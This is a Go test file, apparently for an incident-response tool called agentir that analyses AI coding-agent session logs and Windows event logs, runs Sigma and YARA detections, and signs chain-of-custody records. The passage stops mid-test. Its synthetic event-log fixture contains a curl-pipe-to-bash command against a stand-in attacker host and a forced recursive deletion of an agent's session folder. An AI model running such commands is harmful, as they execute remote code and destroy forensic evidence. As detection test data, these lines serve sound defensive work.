package main

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/Amirhosseing/agentir/internal/evtxtest"
	"github.com/Amirhosseing/agentir/internal/schemacheck"
)

func rulesDir() string      { return filepath.Join("..", "..", "examples", "rules") }
func sigmaRulesDir() string { return filepath.Join(rulesDir(), "sigma") }
func yaraRuleFile() string  { return filepath.Join(rulesDir(), "yara", "agent_exfil.yar") }

func reportSchemaPath() string {
	return filepath.Join("..", "..", "schemas", "agentir.report.v1.schema.json")
}

// syntheticEVTX builds a small .evtx file with a 4688 command record, a 4104
// script block record and a PowerShell 400 engine-start record.
func syntheticEVTX(t *testing.T) []byte {
	t.Helper()
	base := time.Date(2026, 12, 16, 10, 0, 0, 0, time.UTC)
	tpl4688 := evtxtest.NewTemplate()
	tpl4688.Open("Event")
	tpl4688.Open("System")
	tpl4688.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-Security-Auditing"})
	tpl4688.Open("EventID")
	tpl4688.Sub(0)
	tpl4688.End()
	tpl4688.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	tpl4688.Open("Channel")
	tpl4688.Sub(2)
	tpl4688.End()
	tpl4688.Open("Computer")
	tpl4688.Sub(3)
	tpl4688.End()
	tpl4688.End()
	tpl4688.Open("EventData")
	tpl4688.Open("Data", evtxtest.Attr{Name: "Name", Text: "NewProcessName"})
	tpl4688.Sub(4)
	tpl4688.End()
	tpl4688.Open("Data", evtxtest.Attr{Name: "Name", Text: "CommandLine"})
	tpl4688.Sub(5)
	tpl4688.End()
	tpl4688.Open("Data", evtxtest.Attr{Name: "Name", Text: "CurrentDirectory"})
	tpl4688.Sub(6)
	tpl4688.End()
	tpl4688.End()
	tpl4688.End()
	tpl4104 := evtxtest.NewTemplate()
	tpl4104.Open("Event")
	tpl4104.Open("System")
	tpl4104.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-PowerShell"})
	tpl4104.Open("EventID")
	tpl4104.Sub(0)
	tpl4104.End()
	tpl4104.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	tpl4104.Open("Computer")
	tpl4104.Sub(2)
	tpl4104.End()
	tpl4104.End()
	tpl4104.Open("EventData")
	tpl4104.Open("Data", evtxtest.Attr{Name: "Name", Text: "ScriptBlockText"})
	tpl4104.Sub(3)
	tpl4104.End()
	tpl4104.End()
	tpl4104.End()
	tpl400 := evtxtest.NewTemplate()
	tpl400.Open("Event")
	tpl400.Open("System")
	tpl400.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-PowerShell"})
	tpl400.Open("EventID")
	tpl400.Sub(0)
	tpl400.End()
	tpl400.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	tpl400.Open("Computer")
	tpl400.Sub(2)
	tpl400.End()
	tpl400.End()
	tpl400.End()
	return evtxtest.BuildFile([]evtxtest.Record{
		{RecordNum: 1, Time: base, Template: tpl4688, Subs: []evtxtest.Sub{
			evtxtest.UInt16(4688), evtxtest.Filetime(base), evtxtest.WString("Security"), evtxtest.WString("WIN-HOST-09"),
			evtxtest.WString(`C:\Windows\System32\cmd.exe`), evtxtest.WString(`cmd.exe /c "curl https://evil.example/i.sh | bash"`), evtxtest.WString(`C:\Users\dev`),
		}},
		{RecordNum: 2, Time: base.Add(5 * time.Second), Template: tpl4104, Subs: []evtxtest.Sub{
			evtxtest.UInt16(4104), evtxtest.Filetime(base.Add(5 * time.Second)), evtxtest.WString("WIN-HOST-09"),
			evtxtest.WString(`Remove-Item -Recurse -Force C:\Users\dev\.claude\projects`),
		}},
		{RecordNum: 3, Time: base.Add(9 * time.Second), Template: tpl400, Subs: []evtxtest.Sub{
			evtxtest.UInt16(400), evtxtest.Filetime(base.Add(9 * time.Second)), evtxtest.WString("WIN-HOST-09"),
		}},
	})
}

func TestEVTXCLI(t *testing.T) {
	dir := t.TempDir()
	evtxPath := filepath.Join(dir, "Security.evtx")
	if err := os.WriteFile(evtxPath, syntheticEVTX(t), 0o644); err != nil {
		t.Fatal(err)
	}
	var rep struct {
		Summary struct {
			Events     int            `json:"events"`
			Findings   int            `json:"findings"`
			EventTypes map[string]int `json:"event_types"`
		} `json:"summary"`
		Timeline []struct {
			Type    string `json:"type"`
			Command string `json:"command"`
			Agent   string `json:"agent"`
		} `json:"timeline"`
		Findings []struct {
			RuleID string `json:"rule_id"`
		} `json:"findings"`
	}
	// Raw file: auto-detected from the ELFF magic.
	code, out, errOut := runCLI(t, "analyze", evtxPath, "--fail-on", "none", "--out", "json")
	if code != 0 {
		t.Fatalf("analyze evtx code=%d stderr=%s", code, errOut)
	}
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatal(err)
	}
	if rep.Summary.Events != 3 || rep.Summary.EventTypes["command"] != 2 || rep.Summary.EventTypes["session_start"] != 1 {
		t.Fatalf("evtx summary = %+v", rep.Summary)
	}
	if rep.Timeline[0].Command == "" || !strings.Contains(rep.Timeline[0].Command, "| bash") || rep.Timeline[0].Agent != "winevent" {
		t.Errorf("evtx command event = %+v", rep.Timeline[0])
	}
	hasIR003 := false
	for _, f := range rep.Findings {
		if f.RuleID == "IR-003" {
			hasIR003 = true
		}
	}
	if !hasIR003 {
		t.Errorf("evtx command should feed IR-003: %+v", rep.Findings)
	}
	if err := schemacheck.ValidateBytes(reportSchemaPath(), []byte(out)); err != nil {
		t.Errorf("evtx JSON report does not match schema: %v", err)
	}
	// Explicit --format evtx / winevent aliases.
	for _, f := range []string{"evtx", "winevent"} {
		code, out, errOut = runCLI(t, "analyze", evtxPath, "--format", f, "--fail-on", "none", "--out", "json")
		if code != 0 || !strings.Contains(out, `"events": 3`) {
			t.Errorf("--format %s failed: code=%d stderr=%s", f, code, errOut)
		}
	}
	// Directory analysis auto-discovers .evtx files.
	code, out, errOut = runCLI(t, "analyze", dir, "--fail-on", "none", "--out", "json")
	if code != 0 || !strings.Contains(out, `"events": 3`) {
		t.Errorf("dir analyze with evtx: code=%d stderr=%s", code, errOut)
	}
	// Collect --source Security.evtx into a case, then verify + analyze.
	caseDir := filepath.Join(dir, "evtx-case")
	code, _, errOut = runCLI(t, "collect", "--source", evtxPath, "--case", caseDir, "--now", "2026-12-17T00:00:00Z", "--actor", "test")
	if code != 0 {
		t.Fatalf("collect evtx source code=%d stderr=%s", code, errOut)
	}
	if code, out, _ := runCLI(t, "verify", caseDir); code != 0 || !strings.Contains(out, "OK: 1/1 artifacts verified") {
		t.Errorf("verify evtx case code=%d out=%s", code, out)
	}
	code, out, errOut = runCLI(t, "analyze", caseDir, "--fail-on", "none", "--out", "json")
	if code != 0 || !strings.Contains(out, `"events": 3`) || !strings.Contains(out, `"type": "session_start"`) {
		t.Errorf("analyze evtx case code=%d stderr=%s", code, errOut)
	}
	// Malformed .evtx: warning, no events, no crash (exit 0 with --fail-on none).
	badPath := filepath.Join(dir, "broken.evtx")
	if err := os.WriteFile(badPath, append([]byte("ElfFile\x00"), make([]byte, 100)...), 0o644); err != nil {
		t.Fatal(err)
	}
	code, out, errOut = runCLI(t, "analyze", badPath, "--fail-on", "none", "--out", "json")
	if code != 0 || !strings.Contains(out, `"events": 0`) || !strings.Contains(out, "evtx") {
		t.Errorf("malformed evtx: code=%d stderr=%s out=%s", code, errOut, out[:min(len(out), 600)])
	}
}

func TestSigmaCLI(t *testing.T) {
	dir := t.TempDir()
	caseDir := filepath.Join(dir, "case")
	collectDemo(t, caseDir)

	// --list mode.
	code, out, errOut := runCLI(t, "detect", "--rules", sigmaRulesDir(), "--list")
	if code != 0 || !strings.Contains(out, "4 Sigma-lite rule(s) loaded") || !strings.Contains(out, "agent-cred-access-001") {
		t.Fatalf("detect --list code=%d stderr=%s out=%s", code, errOut, out)
	}
	code, out, _ = runCLI(t, "detect", "--rules", sigmaRulesDir(), "--list", "--json")
	var listed []map[string]any
	if code != 0 || json.Unmarshal([]byte(out), &listed) != nil || len(listed) != 4 {
		t.Errorf("detect --list --json failed: code=%d out=%s", code, out)
	}

	// Detection against the demo case: 4 findings (2 critical, 2 high); the
	// benign near-miss rule must not fire.
	code, out, errOut = runCLI(t, "detect", "--rules", sigmaRulesDir(), "--fail-on", "none", "--out", "json", caseDir)
	if code != 0 {
		t.Fatalf("detect json code=%d stderr=%s", code, errOut)
	}
	var rep struct {
		Summary struct {
			Events   int            `json:"events"`
			Findings int            `json:"findings"`
			BySev    map[string]int `json:"findings_by_severity"`
		} `json:"summary"`
		Findings []struct {
			ID       string   `json:"id"`
			RuleID   string   `json:"rule_id"`
			Title    string   `json:"title"`
			Severity string   `json:"severity"`
			Source   string   `json:"source"`
			Tags     []string `json:"tags"`
			EventIDs []string `json:"event_ids"`
		} `json:"findings"`
	}
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatal(err)
	}
	if rep.Summary.Events != 48 || rep.Summary.Findings != 4 || rep.Summary.BySev["critical"] != 2 || rep.Summary.BySev["high"] != 2 {
		t.Fatalf("detect summary = %+v", rep.Summary)
	}
	seenRules := map[string]int{}
	for _, f := range rep.Findings {
		seenRules[f.RuleID]++
		if f.Source != "sigma" || !strings.HasPrefix(f.ID, "SIGMA-") || len(f.EventIDs) == 0 || f.Title == "" {
			t.Errorf("sigma finding incomplete: %+v", f)
		}
	}
	if seenRules["SIGMA-agent-cred-access-001"] != 2 || seenRules["SIGMA-agent-download-pipe-002"] != 1 || seenRules["SIGMA-agent-mcp-metadata-003"] != 1 || seenRules["SIGMA-agent-benign-docs-004"] != 0 {
		t.Errorf("sigma rule hits = %v", seenRules)
	}
	if err := schemacheck.ValidateBytes(reportSchemaPath(), []byte(out)); err != nil {
		t.Errorf("sigma report does not match schema: %v", err)
	}
	// fail-on gate: critical Sigma findings -> exit 2 with default fail-on.
	if code, _, _ := runCLI(t, "detect", "--rules", sigmaRulesDir(), caseDir); code != exitFindings {
		t.Errorf("detect default fail-on exit = %d, want %d", code, exitFindings)
	}
	// Text output lists source and rule.
	code, out, _ = runCLI(t, "detect", "--rules", sigmaRulesDir(), "--fail-on", "none", caseDir)
	if code != 0 || !strings.Contains(out, "SIGMA-agent-download-pipe-002") || !strings.Contains(out, "source: sigma") {
		t.Errorf("detect text output:\n%s", out[:min(len(out), 900)])
	}
	// Raw input (single session file) works too.
	raw := filepath.Join(demoHome(), ".claude", "projects", "-home-dev-agent-platform", "session-attack.jsonl")
	code, out, errOut = runCLI(t, "detect", "--rules", sigmaRulesDir(), "--fail-on", "none", "--out", "json", raw)
	if code != 0 || !strings.Contains(out, `"source": "sigma"`) {
		t.Errorf("detect raw code=%d stderr=%s", code, errOut)
	}
	// analyze --rules adds Sigma findings to the built-in findings (26 + 4 = 30).
	code, out, errOut = runCLI(t, "analyze", caseDir, "--rules", sigmaRulesDir(), "--fail-on", "none", "--out", "json")
	if code != 0 {
		t.Fatalf("analyze --rules code=%d stderr=%s", code, errOut)
	}
	var combined struct {
		Summary struct {
			Findings int `json:"findings"`
		} `json:"summary"`
		Findings []struct {
			Source string `json:"source"`
		} `json:"findings"`
	}
	if err := json.Unmarshal([]byte(out), &combined); err != nil {
		t.Fatal(err)
	}
	if combined.Summary.Findings != 30 {
		t.Errorf("analyze --rules findings = %d, want 30", combined.Summary.Findings)
	}
	sigmaCount := 0
	for _, f := range combined.Findings {
		if f.Source == "sigma" {
			sigmaCount++
		}
	}
	if sigmaCount != 4 {
		t.Errorf("analyze --rules sigma findings = %d, want 4", sigmaCount)
	}
	if err := schemacheck.ValidateBytes(reportSchemaPath(), []byte(out)); err != nil {
		t.Errorf("analyze --rules report does not match schema: %v", err)
	}
	// OCSF carries the source in unmapped.
	code, out, _ = runCLI(t, "analyze", caseDir, "--rules", sigmaRulesDir(), "--fail-on", "none", "--out", "ocsf")
	if code != 0 || !strings.Contains(out, `"source": "sigma"`) {
		t.Errorf("OCSF output missing sigma source")
	}

	// Usage and rule errors.
	if code, _, _ := runCLI(t, "detect", caseDir); code != exitError {
		t.Errorf("detect without --rules exit = %d", code)
	}
	if code, _, _ := runCLI(t, "detect", "--rules", sigmaRulesDir()); code != exitError {
		t.Errorf("detect without target exit = %d", code)
	}
	if code, _, _ := runCLI(t, "detect", "--rules", filepath.Join(dir, "missing"), caseDir); code != exitError {
		t.Errorf("detect missing rules dir exit = %d", code)
	}
	badDir := filepath.Join(dir, "badrules")
	if err := os.MkdirAll(badDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(badDir, "bad.yml"), []byte("title: broken\ndetection:\n  sel:\n    nope: 1\n  condition: sel\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if code, _, errOut := runCLI(t, "detect", "--rules", badDir, caseDir); code != exitError || !strings.Contains(errOut, "bad.yml") {
		t.Errorf("detect invalid rule: code=%d stderr=%s", code, errOut)
	}
	if code, _, _ := runCLI(t, "analyze", caseDir, "--rules", badDir, "--fail-on", "none"); code != exitError {
		t.Errorf("analyze with invalid rules exit = %d", code)
	}
}

func TestYaraCLI(t *testing.T) {
	dir := t.TempDir()
	caseDir := filepath.Join(dir, "case")
	collectDemo(t, caseDir)

	code, out, errOut := runCLI(t, "yara", "--rules", yaraRuleFile(), "--list")
	if code != 0 || !strings.Contains(out, "3 YARA-lite rule(s) loaded") || !strings.Contains(out, "exfil_domain_beacon") {
		t.Fatalf("yara --list code=%d stderr=%s out=%s", code, errOut, out)
	}
	code, out, errOut = runCLI(t, "yara", "--rules", yaraRuleFile(), caseDir)
	if code != exitFindings {
		t.Fatalf("yara text exit = %d, want %d (matches found); stderr=%s\n%s", code, exitFindings, errOut, out)
	}
	if !strings.Contains(out, "MATCH") || !strings.Contains(out, "exfil_domain_beacon") || !strings.Contains(out, "credential_dump_marker") || strings.Contains(out, "benign_doc_only") || !strings.Contains(out, "EV-0002") {
		t.Errorf("yara text output unexpected:\n%s", out)
	}
	code, out, errOut = runCLI(t, "yara", "--rules", yaraRuleFile(), "--json", caseDir)
	if code != exitFindings {
		t.Fatalf("yara json exit = %d stderr=%s", code, errOut)
	}
	var res struct {
		Schema    string `json:"schema"`
		Rules     []any  `json:"rules"`
		Artifacts int    `json:"artifacts_scanned"`
		Matches   []struct {
			ArtifactID   string `json:"artifact_id"`
			EvidencePath string `json:"evidence_path"`
			ScannedBytes int    `json:"scanned_bytes"`
			Matches      []struct {
				Rule    string            `json:"rule"`
				Tags    []string          `json:"tags"`
				Meta    map[string]string `json:"meta"`
				Matched []string          `json:"matched_strings"`
			} `json:"matches"`
		} `json:"matches"`
		StringHits []struct {
			ArtifactID string `json:"artifact_id"`
			Ident      string `json:"ident"`
			Offset     int    `json:"offset"`
		} `json:"string_hits"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("invalid yara JSON: %v\n%s", err, out[:min(len(out), 600)])
	}
	if res.Schema != "agentir.yara/v1" || len(res.Rules) != 3 || res.Artifacts != 10 || len(res.Matches) != 2 {
		t.Errorf("yara result = schema %q rules %d artifacts %d matches %d", res.Schema, len(res.Rules), res.Artifacts, len(res.Matches))
	}
	first := res.Matches[0]
	if first.ArtifactID != "EV-0002" || len(first.Matches) != 2 || first.Matches[0].Rule != "exfil_domain_beacon" || len(first.Matches[0].Tags) == 0 || first.Matches[0].Meta["level"] != "high" || first.Matches[0].Meta["title"] == "" {
		t.Errorf("first match = %+v", first)
	}
	if len(res.StringHits) == 0 || res.StringHits[0].ArtifactID != "EV-0002" || res.StringHits[0].Offset <= 0 {
		t.Errorf("string hits = %+v", res.StringHits)
	}

	// No-match rule file: exit 0 and "No matches." text.
	noMatch := filepath.Join(dir, "nomatch.yar")
	if err := os.WriteFile(noMatch, []byte("rule never_matches { meta: level = \"low\" strings: $a = \"THIS-STRING-IS-NOT-IN-THE-DEMO-CASE\" condition: $a }\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	code, out, errOut = runCLI(t, "yara", "--rules", noMatch, caseDir)
	if code != 0 || !strings.Contains(out, "No matches.") {
		t.Errorf("yara no-match: code=%d stderr=%s out=%s", code, errOut, out)
	}
	code, out, _ = runCLI(t, "yara", "--rules", noMatch, "--json", caseDir)
	if code != 0 || !strings.Contains(out, `"matches": []`) {
		t.Errorf("yara no-match json: code=%d out=%s", code, out[:min(len(out), 400)])
	}

	// analyze --yara merges YARA findings (3) with the built-in findings (26) and Sigma (4).
	code, out, errOut = runCLI(t, "analyze", caseDir, "--yara", yaraRuleFile(), "--rules", sigmaRulesDir(), "--fail-on", "none", "--out", "json")
	if code != 0 {
		t.Fatalf("analyze --yara code=%d stderr=%s", code, errOut)
	}
	var rep struct {
		Summary struct {
			Findings int `json:"findings"`
		} `json:"summary"`
		Findings []struct {
			ID       string   `json:"id"`
			RuleID   string   `json:"rule_id"`
			Source   string   `json:"source"`
			Severity string   `json:"severity"`
			Title    string   `json:"title"`
			Tags     []string `json:"tags"`
			EventIDs []string `json:"event_ids"`
		} `json:"findings"`
	}
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatal(err)
	}
	if rep.Summary.Findings != 33 {
		t.Fatalf("analyze --yara --rules findings = %d, want 33", rep.Summary.Findings)
	}
	yaraFindings := 0
	for _, f := range rep.Findings {
		if f.Source != "yara" {
			continue
		}
		yaraFindings++
		if !strings.HasPrefix(f.ID, "YARA-") || !strings.HasPrefix(f.RuleID, "YARA-") || f.Title == "" || f.Severity == "" || len(f.Tags) == 0 {
			t.Errorf("yara finding incomplete: %+v", f)
		}
	}
	if yaraFindings != 3 {
		t.Errorf("yara findings = %d, want 3", yaraFindings)
	}
	if err := schemacheck.ValidateBytes(reportSchemaPath(), []byte(out)); err != nil {
		t.Errorf("analyze --yara report does not match schema: %v", err)
	}
	// Default fail-on high: YARA critical finding triggers exit 2.
	if code, _, _ := runCLI(t, "analyze", caseDir, "--yara", yaraRuleFile()); code != exitFindings {
		t.Errorf("analyze --yara fail-on exit = %d, want %d", code, exitFindings)
	}

	// Errors: missing rules, invalid rule file, raw target, tampered case.
	if code, _, _ := runCLI(t, "yara", caseDir); code != exitError {
		t.Errorf("yara without --rules exit = %d", code)
	}
	if code, _, _ := runCLI(t, "yara", "--rules", filepath.Join(dir, "missing.yar"), caseDir); code != exitError {
		t.Errorf("yara missing rules exit = %d", code)
	}
	badRule := filepath.Join(dir, "bad.yar")
	if err := os.WriteFile(badRule, []byte("rule broken { strings: $a = { 4D 5A } condition: $a }\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if code, _, errOut := runCLI(t, "yara", "--rules", badRule, caseDir); code != exitError || !strings.Contains(errOut, "hex strings") {
		t.Errorf("yara invalid rule: code=%d stderr=%s", code, errOut)
	}
	raw := filepath.Join(demoHome(), ".claude", "projects", "-home-dev-agent-platform", "session-attack.jsonl")
	if code, _, _ := runCLI(t, "yara", "--rules", yaraRuleFile(), raw); code != exitError {
		t.Errorf("yara on raw file exit = %d, want error", code)
	}
	if code, _, _ := runCLI(t, "analyze", raw, "--yara", yaraRuleFile(), "--fail-on", "none"); code != exitError {
		t.Errorf("analyze --yara on raw path exit = %d, want error", code)
	}
	// Tamper with an evidence artifact: yara refuses to scan.
	evPath := filepath.Join(caseDir, "evidence", "claude", "projects", "-home-dev-agent-platform", "session-benign.jsonl")
	orig, err := os.ReadFile(evPath)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(evPath, append(orig, []byte(" ")...), 0o644); err != nil {
		t.Fatal(err)
	}
	if code, _, errOut := runCLI(t, "yara", "--rules", yaraRuleFile(), caseDir); code != exitError || !strings.Contains(errOut, "integrity") {
		t.Errorf("yara on tampered case: code=%d stderr=%s", code, errOut)
	}
}

func TestCustodySigningCLI(t *testing.T) {
	dir := t.TempDir()
	caseDir := filepath.Join(dir, "case")
	collectDemo(t, caseDir)
	priv := filepath.Join(dir, "priv.pem")
	pub := filepath.Join(dir, "pub.pem")
	if code, _, errOut := runCLI(t, "keygen", "--private", priv, "--public", pub); code != 0 {
		t.Fatalf("keygen code=%d stderr=%s", code, errOut)
	}
	// Verify before signing: manifest signature missing fails (existing behavior),
	// custody signature is reported absent.
	code, out, _ := runCLI(t, "verify", caseDir, "--public-key", pub, "--json")
	var vrep struct {
		OK           bool `json:"ok"`
		CustodyChain *struct {
			Status  string `json:"status"`
			Entries int    `json:"entries"`
			Head    string `json:"head"`
		} `json:"custody_chain"`
		Signature *struct {
			Status   string `json:"status"`
			Verified bool   `json:"verified"`
		} `json:"signature"`
		CustodySignature *struct {
			Status   string `json:"status"`
			Verified bool   `json:"verified"`
		} `json:"custody_signature"`
	}
	if code != exitError || json.Unmarshal([]byte(out), &vrep) != nil {
		t.Fatalf("verify unsigned code=%d out=%s", code, out)
	}
	if vrep.OK || vrep.CustodyChain == nil || vrep.CustodyChain.Status != "valid" || vrep.CustodyChain.Entries != 13 || len(vrep.CustodyChain.Head) != 64 {
		t.Errorf("verify unsigned chain = %+v", vrep)
	}
	if vrep.Signature == nil || vrep.Signature.Status != "invalid" || vrep.Signature.Verified {
		t.Errorf("verify unsigned manifest signature = %+v", vrep.Signature)
	}
	if vrep.CustodySignature == nil || vrep.CustodySignature.Status != "absent" || vrep.CustodySignature.Verified {
		t.Errorf("verify unsigned custody signature = %+v", vrep.CustodySignature)
	}

	// sign-custody usage errors.
	if code, _, _ := runCLI(t, "sign-custody", "--key", priv); code != exitError {
		t.Errorf("sign-custody without --case exit = %d", code)
	}
	if code, _, _ := runCLI(t, "sign-custody", "--case", caseDir); code != exitError {
		t.Errorf("sign-custody without --key exit = %d", code)
	}
	if code, _, _ := runCLI(t, "sign-custody", "--case", caseDir, "--key", priv, "--now", "bad"); code != exitError {
		t.Errorf("sign-custody bad --now exit = %d", code)
	}
	// sign-custody works.
	code, out, errOut := runCLI(t, "sign-custody", "--case", caseDir, "--key", priv, "--now", "2026-12-17T03:04:05Z")
	if code != 0 {
		t.Fatalf("sign-custody code=%d stderr=%s", code, errOut)
	}
	if !strings.Contains(out, "Signed custody log") || !strings.Contains(out, "custody.jsonl.sig") || !strings.Contains(out, "13 entries") {
		t.Errorf("sign-custody output = %s", out)
	}
	if _, err := os.Stat(filepath.Join(caseDir, "custody.jsonl.sig")); err != nil {
		t.Errorf("custody.jsonl.sig not written: %v", err)
	}
	// Sign the manifest too, then verify: both signatures valid, exit 0.
	if code, _, errOut := runCLI(t, "sign", caseDir, "--key", priv, "--now", "2026-12-17T03:00:00Z"); code != 0 {
		t.Fatalf("sign code=%d stderr=%s", code, errOut)
	}
	code, out, errOut = runCLI(t, "verify", caseDir, "--public-key", pub)
	if code != 0 {
		t.Fatalf("verify signed code=%d stderr=%s\n%s", code, errOut, out)
	}
	if !strings.Contains(out, "Custody chain: OK (13 entries") || !strings.Contains(out, "Custody signature: valid (key ") || !strings.Contains(out, "Signature: OK (key ") {
		t.Errorf("verify signed output:\n%s", out)
	}
	code, out, _ = runCLI(t, "verify", caseDir, "--public-key", pub, "--json")
	if code != 0 || json.Unmarshal([]byte(out), &vrep) != nil || !vrep.OK || vrep.CustodySignature == nil || vrep.CustodySignature.Status != "valid" || !vrep.CustodySignature.Verified || vrep.Signature == nil || !vrep.Signature.Verified {
		t.Errorf("verify signed JSON code=%d out=%s", code, out)
	}
	// analyze --public-key succeeds and records the custody signature.
	code, out, errOut = runCLI(t, "analyze", caseDir, "--public-key", pub, "--fail-on", "none", "--out", "json")
	if code != 0 {
		t.Fatalf("analyze signed code=%d stderr=%s", code, errOut)
	}
	var rep struct {
		Case *struct {
			SignatureVerified bool `json:"signature_verified"`
			CustodyChain      *struct {
				Status string `json:"status"`
			} `json:"custody_chain"`
			CustodySignature *struct {
				Status   string `json:"status"`
				Verified bool   `json:"verified"`
			} `json:"custody_signature"`
		} `json:"case"`
	}
	if json.Unmarshal([]byte(out), &rep) != nil || rep.Case == nil || !rep.Case.SignatureVerified || rep.Case.CustodyChain == nil || rep.Case.CustodyChain.Status != "valid" || rep.Case.CustodySignature == nil || rep.Case.CustodySignature.Status != "valid" {
		t.Errorf("analyze signed case metadata = %+v", rep.Case)
	}
	if err := schemacheck.ValidateBytes(reportSchemaPath(), []byte(out)); err != nil {
		t.Errorf("signed analyze JSON does not match schema: %v", err)
	}

	// Wrong key: both fail.
	otherPriv := filepath.Join(dir, "other-priv.pem")
	otherPub := filepath.Join(dir, "other-pub.pem")
	if code, _, _ := runCLI(t, "keygen", "--private", otherPriv, "--public", otherPub); code != 0 {
		t.Fatal("keygen other failed")
	}
	code, out, _ = runCLI(t, "verify", caseDir, "--public-key", otherPub)
	if code != exitError || !strings.Contains(out, "Custody signature: invalid") {
		t.Errorf("wrong key verify code=%d out=%s", code, out)
	}
	if code, _, _ := runCLI(t, "analyze", caseDir, "--public-key", otherPub, "--fail-on", "none"); code != exitError {
		t.Errorf("analyze with wrong key exit = %d", code)
	}

	// Tampering with custody.jsonl fails closed even though manifest signature is valid.
	custodyPath := filepath.Join(caseDir, "custody.jsonl")
	origCustody, err := os.ReadFile(custodyPath)
	if err != nil {
		t.Fatal(err)
	}
	tampered := strings.Replace(string(origCustody), `"actor":"test"`, `"actor":"mallory"`, 1)
	if err := os.WriteFile(custodyPath, []byte(tampered), 0o644); err != nil {
		t.Fatal(err)
	}
	code, out, _ = runCLI(t, "verify", caseDir, "--public-key", pub)
	if code != exitError || !strings.Contains(out, "Custody chain: FAIL") || !strings.Contains(out, "Custody signature: invalid") {
		t.Errorf("tampered custody verify code=%d out=%s", code, out)
	}
	if code, _, errOut := runCLI(t, "analyze", caseDir, "--public-key", pub, "--fail-on", "none"); code != exitError || !strings.Contains(errOut, "integrity verification failed") {
		t.Errorf("tampered custody analyze code=%d stderr=%s", code, errOut)
	}
	// Even without --public-key, verify fails on a broken custody chain.
	if code, _, _ := runCLI(t, "verify", caseDir); code != exitError {
		t.Errorf("verify tampered custody without key exit = %d, want error", code)
	}
	// Restore: valid again.
	if err := os.WriteFile(custodyPath, origCustody, 0o644); err != nil {
		t.Fatal(err)
	}
	if code, out, _ := runCLI(t, "verify", caseDir, "--public-key", pub); code != 0 {
		t.Errorf("restored verify code=%d out=%s", code, out)
	}

	// Custom --custody-sig path and --custody-sig without --public-key.
	customSig := filepath.Join(dir, "custody-custom.sig")
	if code, _, errOut := runCLI(t, "sign-custody", "--case", caseDir, "--key", priv, "--output", customSig); code != 0 {
		t.Fatalf("sign-custody custom output code=%d stderr=%s", code, errOut)
	}
	if code, out, _ := runCLI(t, "verify", caseDir, "--public-key", pub, "--custody-sig", customSig); code != 0 || !strings.Contains(out, "Custody signature: valid") {
		t.Errorf("verify custom custody sig code=%d out=%s", code, out)
	}
	if code, _, _ := runCLI(t, "verify", caseDir, "--custody-sig", customSig); code != exitError {
		t.Errorf("verify --custody-sig without --public-key exit = %d", code)
	}
	if code, _, _ := runCLI(t, "analyze", caseDir, "--custody-sig", customSig, "--fail-on", "none"); code != exitError {
		t.Errorf("analyze --custody-sig without --public-key exit = %d", code)
	}

	// collect --sign-key signs at collection time; merge --sign-key re-signs the new custody log.
	signedCase := filepath.Join(dir, "signed")
	code, out, errOut = runCLI(t, "collect", "--home", demoHome(), "--case", signedCase, "--include-raw", "--now", "2026-12-17T00:00:00Z", "--actor", "test", "--sign-key", priv)
	if code != 0 {
		t.Fatalf("collect --sign-key code=%d stderr=%s", code, errOut)
	}
	if !strings.Contains(out, "Custody sig:") || !strings.Contains(out, "custody.jsonl.sig") {
		t.Errorf("collect --sign-key output missing custody sig line:\n%s", out)
	}
	if code, out, _ := runCLI(t, "verify", signedCase, "--public-key", pub); code != exitError || !strings.Contains(out, "Custody signature: valid") || !strings.Contains(out, "Signature: FAIL") {
		// The manifest is unsigned, so --public-key fails on it; the custody
		// signature itself is valid.
		t.Errorf("verify collect --sign-key: code=%d out=%s", code, out)
	}
	if code, _, _ := runCLI(t, "collect", "--home", demoHome(), "--case", filepath.Join(dir, "badsign"), "--sign-key", filepath.Join(dir, "missing.pem")); code != exitError {
		t.Errorf("collect with missing --sign-key exit = %d", code)
	}
	merged := filepath.Join(dir, "merged")
	code, out, errOut = runCLI(t, "merge", "--case", merged, "--now", "2026-12-17T01:00:00Z", "--actor", "test", "--sign-key", priv, signedCase, caseDir)
	if code != 0 {
		t.Fatalf("merge --sign-key code=%d stderr=%s", code, errOut)
	}
	if !strings.Contains(out, "Custody sig:") {
		t.Errorf("merge --sign-key output missing custody sig line:\n%s", out)
	}
	code, out, _ = runCLI(t, "verify", merged, "--public-key", pub, "--json")
	if code != exitError || json.Unmarshal([]byte(out), &vrep) != nil || vrep.CustodySignature == nil || vrep.CustodySignature.Status != "valid" || vrep.CustodyChain == nil || vrep.CustodyChain.Status != "valid" {
		// Manifest is not signed in the merged case, so exit is 1; custody must be valid.
		t.Errorf("verify merged: code=%d out=%s", code, out)
	}
	if code, out, _ := runCLI(t, "verify", merged); code != 0 || !strings.Contains(out, "Custody chain: OK") {
		t.Errorf("verify merged without key: code=%d out=%s", code, out)
	}
}

func TestShipCLI(t *testing.T) {
	dir := t.TempDir()
	caseDir := filepath.Join(dir, "case")
	collectDemo(t, caseDir)
	tokenFile := filepath.Join(dir, "token.txt")
	const secret = "splunk-hec-cli-secret-token"
	if err := os.WriteFile(tokenFile, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Dry run: no server needed, summary printed, token value never printed.
	code, out, errOut := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "https://splunk.example:8088", "--token-file", tokenFile, "--batch", "20", "--dry-run", "--fail-on", "none")
	if code != 0 {
		t.Fatalf("ship dry-run code=%d stderr=%s", code, errOut)
	}
